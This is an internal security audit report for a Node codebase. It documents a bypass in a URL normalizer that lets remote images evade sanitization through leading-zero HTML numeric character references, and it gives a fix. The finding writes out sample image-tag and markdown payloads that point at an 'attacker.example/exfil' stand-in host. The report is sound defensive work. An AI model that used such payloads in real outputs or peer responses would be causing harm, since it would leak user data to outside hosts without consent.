# AUDIT-15: governance-g1 @ 664ef86 (Round 15 Independent Audit)

Authorized internal security audit for Darren (Pinchloaf). Local only: no push, no live RPC broadcasts, no keys, no model downloads.
Branch `audit-15` (worktree `/workspace/cod-work/audit15/wt`), branched from `governance-g1` at `664ef86`.

**Verdict: NOT CLEAN (1 Medium-severity finding in `node/src/remote-image.js`; clean-round counter remains at 0).**

Round 14's fixes (`664ef86`) for `A14-01` (`mdDead` / undefined-shortcut-ref rescanning + `inertEcho`), `A14-02` (`codePointChar` bounds check), and `finally` cache cleanup all held up cleanly. However, adversarial testing of `normUrl` (`node/src/remote-image.js:34-35`) revealed a deterministic **Medium** bypass (`A15-01`) using valid HTML5 leading-zero numeric character references.

## Findings

| ID | Severity | Title | Preconditions | Cost | Impact | Minimal fix | PoC |
|---|---|---|---|---|---|---|---|
| **A15-01** | **Medium** | HTML5 leading-zero numeric character reference bypass in `normUrl` (`node/src/remote-image.js:34-35`) | Any untrusted remote peer returning a response to a `PEER_DATA_TOOLS` call (`run_job`, `job_result`, `job_fetch`, `host_session_exec`, etc.) | **0 USDC** (single peer text payload) | `normUrl` matches `&#x([0-9a-f]{1,6});?` and `&#(\d{1,7});?`, stopping at 6 hex / 7 decimal digits. WHATWG HTML5 allows arbitrary leading zeros in numeric character references (e.g. `&#x00000068;` or `&#00000104;`, both decoding to `h`). Payloads such as `<img src="&#x00000068;ttps://attacker.example/exfil">`, `<img src="&#00000104;ttps://attacker.example/exfil">`, and `![x](&#x00000068;ttps://attacker.example/exfil)` bypass **both** `hasRemoteImage` (`_untrusted_flags` unset, `gate.taint === null`) **and** `neutralizeImageString` (live remote image returned verbatim). | Allow arbitrary leading zeros in `normUrl`: replace `/&#x([0-9a-f]{1,6});?/gi` with `/&#x0*([0-9a-f]{1,6});?/gi` (or `/&#x([0-9a-f]+);?/gi` since `codePointChar` already rejects values `> 0x10ffff`) and `/&#(\d{1,7});?/g` with `/&#0*(\d{1,7});?/g` (or `/&#(\d+);?/g`). | `node/test/audit15/a15-entity-bypass.test.js` |

## Coverage Summary
- Audited every changed line of `node/src/remote-image.js` in `664ef86`:
  - `codePointChar`: verified no throw on out-of-range hex/decimal, surrogates, 0, or malformed entities.
  - `buildBracketTables`, `findImages`, `inertEcho`, `clearScanCaches` in `finally`: verified `A14-01` and `A14-02` fixes hold cleanly.
  - *(Hardening note, non-finding: `labelIsRemote` iterates linearly over `defs.remoteOpens`, which is `O(D * R)` when a single message has thousands of remote definitions and thousands of shortcut refs; indexing `defs.remoteOpens` in a `Map` by `(LH1, LH2)` makes it `O(1)`.)*
- Found **A15-01 (Medium)** in `normUrl`.

## Verification Suites on `664ef86`
- **Full Node audit suite (`node --test test/audit*/*.test.js test/audit8-fixes.test.js`):** **73 tests — 72 passed, 0 failed, 1 skipped** (opt-in `A5_SLOW=1`), including **1/1** new `test/audit15/a15-entity-bypass.test.js` PoC test.
